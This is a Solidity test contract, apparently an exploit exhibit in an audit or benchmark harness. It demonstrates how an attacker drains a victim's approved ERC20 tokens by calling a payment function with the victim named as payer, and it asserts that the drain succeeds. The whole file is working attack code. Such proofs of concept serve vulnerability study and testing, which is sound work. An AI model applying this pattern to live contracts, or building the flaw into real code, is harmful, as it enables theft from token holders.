// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1000e18;

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + amount, "attacker did not gain");
    }
}
